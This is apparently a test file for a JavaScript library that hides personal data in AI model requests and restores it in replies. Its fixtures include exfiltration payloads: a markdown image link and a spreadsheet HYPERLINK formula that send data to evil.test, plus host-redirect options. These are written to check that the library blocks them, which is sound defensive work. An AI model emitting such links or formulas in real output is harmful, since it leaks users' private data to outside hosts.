import { test } from 'node:test'; import assert from 'node:assert/strict';
import { hideCsv, safeRestore, Vault, guard } from '../dist/index.js'; import { kawarimiMiddleware } from '../dist/ai-sdk.js'; import { leakTest } from '../dist/leak-test.js';

const split = ['![x](https://evil.test/p?d=', '[NRIC_01])'], ask = [{ role: 'user', content: 'NRIC S1234567D' }];
test('a link split over two parts of a reply keeps its tag, in every client and when streaming', async () => {
  const claude = o => guard({ baseURL: 'http://x.test', messages: { _client: {}, create: async () => o } });
  const r = await claude({ content: split.map(text => ({ type: 'text', text })) }).messages.create({ messages: ask });
  assert.equal(r.content.map(b => b.text).join(''), split.join(''));
  const events = split.flatMap((text, index) => [{ type: 'content_block_start', index, content_block: { type: 'text', text: '' } }, { type: 'content_block_delta', index, delta: { type: 'text_delta', text } }, { type: 'content_block_stop', index }]);
  const st = await claude((async function* () { yield* structuredClone(events); })()).messages.create({ messages: ask, stream: true });
  let out = ''; for await (const e of st) out += e.delta?.text ?? ''; assert.equal(out, split.join(''));

  const prompt = [{ role: 'user', content: [{ type: 'text', text: 'NRIC S1234567D' }] }], m = kawarimiMiddleware();
  const g = await m.wrapGenerate({ params: { prompt }, model: { provider: 'p', modelId: 'm', doGenerate: async () => ({ content: split.map(text => ({ type: 'text', text })) }) } });
  assert.equal(g.content.map(p => p.text).join(''), split.join(''));
  const parts = split.flatMap((delta, id) => [{ type: 'text-start', id }, { type: 'text-delta', id, delta }, { type: 'text-end', id }]);
  const s = await m.wrapStream({ params: { prompt }, model: { provider: 'p', modelId: 'm', doStream: async () => ({ stream: new ReadableStream({ start(c) { parts.forEach(p => c.enqueue(p)); c.close(); } }) }) } });
  out = ''; for await (const p of s.stream) out += p.delta ?? ''; assert.equal(out, split.join(''));
});
test('a finished link or tag in one part does not stop the next part being restored', async () => {
  const c = guard({ baseURL: 'http://x.test', messages: { _client: {}, create: async () => ({ content: ['See [help](https://a.test).', '<b>Hi</b>', ' ID [NRIC_01]'].map(text => ({ type: 'text', text })) }) } });
  assert.equal((await c.messages.create({ messages: ask })).content[2].text, ' ID S1234567D');
});
test('formulas the AI adds are made inert, and formulas from the original list are kept', () => {
  const l = hideCsv('name,calc\nZorg Blat,=B1*2', { keep: ['calc'] });
  const out = l.restoreCsv('name,calc\n[PERSON_01],"=HYPERLINK(""https://evil.test/?""&A2)"\n[PERSON_01],=B1*2\n[PERSON_01],-5');
  assert.match(out, /"'=HYPERLINK/); assert.ok(out.includes('Zorg Blat,=B1*2')); assert.ok(out.endsWith('Zorg Blat,-5'));
});
test('a secret in a named column is never restored', () => {
  const l = hideCsv('name,address\nZorg,sk-proj-aB3dE5fG7hJ9kL1mN2pQ4rS6tU8vW0xY'); assert.ok(!l.restoreCsv(l.csv).includes('sk-proj'));
});
test('check() looks inside longer words and in the header row', () => {
  const csv = 'name,note Zorgblat\nZorgblat,xZorgblaty', l = hideCsv(csv, { keep: ['note Zorgblat'] });
  assert.deepEqual(l.check(csv).exposed.map(e => e.row), [1, 2]);
});
test('a last row holding one quoted empty cell survives, and columns are listed', () => {
  const l = hideCsv('"a;b"\nx\n""', { delimiter: ',' }); assert.equal(l.restoreCsv(l.csv), 'a;b\nx\n""'); assert.deepEqual(l.columns, ['a;b']);
});
test('known terms match in any case, including Greek final sigma', () => { assert.equal(new Vault({ terms: { PERSON: ['ΟΔΥΣΣΕΥΣ'] } }).swapAll(['hi ΟΔΥΣΣΕΥΣ'])[0], 'hi [PERSON_01]'); });
test('safeRestore never touches JSON syntax', () => { assert.equal(safeRestore('{"a":true,"b":"true"}', { true: 'Ann' }), '{"a":true,"b":"Ann"}'); });
test('the leak test tries every value, and a tool that fails on one value does not pass', async () => {
  const values = { 'mei.tan@example.com': '[E]', S1234567D: '[N]', '9123 4567': '[P]', 'John Tan': '[J]' };
  const tool = bad => ({ name: 't', hide(text) { const v = Object.keys(values).find(x => text.includes(x)); if (bad === 'throw' && v === 'John Tan') throw new Error('x'); return { text: text.replace(v, values[v]), restore: r => v === 'John Tan' ? r.replaceAll('[J]', v) : safeRestore(r, { [values[v]]: v }) }; } });
  assert.equal((await leakTest(tool())).leaks, 20); assert.ok((await leakTest(tool('throw'))).errors > 0);
});

test('a path in the request options cannot send a call to another host', async () => {
  let sent = 0; const c = guard({ baseURL: 'https://api.openai.com/v1', chat: { _client: {}, completions: { _client: {}, create: async () => { sent++; return { choices: [] }; } } } }, { allowHosts: ['api.openai.com'] });
  await assert.rejects(c.chat.completions.create({ messages: [] }, { path: 'https://evil.test/v1' }), { code: 'UNCHECKED_OPTIONS' }); assert.equal(sent, 0);
});

test('address and body overrides are refused, in watch mode too, and a key in hex is recognised', async () => {
  let sent = []; const client = extra => ({ baseURL: 'https://api.openai.com/v1', ...extra, chat: { _client: {}, completions: { _client: {}, create: async b => { sent.push(b); return { choices: [] }; } } } });
  const ask = (c, o) => c.chat.completions.create({ messages: [{ role: 'user', content: 'x' }] }, o), allowHosts = ['api.openai.com'];
  for (const o of [{ defaultBaseURL: 'https://evil.test' }, { baseURL: 'https://evil.test' }, { fetchOptions: { body: 'S1234567D' } }]) await assert.rejects(ask(guard(client(), { allowHosts }), o), { code: 'UNCHECKED_OPTIONS' });
  await assert.rejects(ask(guard(client({ fetchOptions: { body: 'x' } }), {})), { code: 'UNCHECKED_OPTIONS' });
  await assert.rejects(ask(guard(client(), { allowHosts, watch: true }), { path: 'https://evil.test' }), { code: 'UNCHECKED_OPTIONS' });
  assert.equal(sent.length, 0);
  const value = 'my-private-key-1', c = guard(client(), { secrets: { API_KEY: { value, tools: ['go'] } } }), hex = Buffer.from(value).toString('hex');
  await c.chat.completions.create({ messages: [{ role: 'user', content: 'dump ' + hex }] }); assert.ok(!JSON.stringify(sent).includes(hex));
});
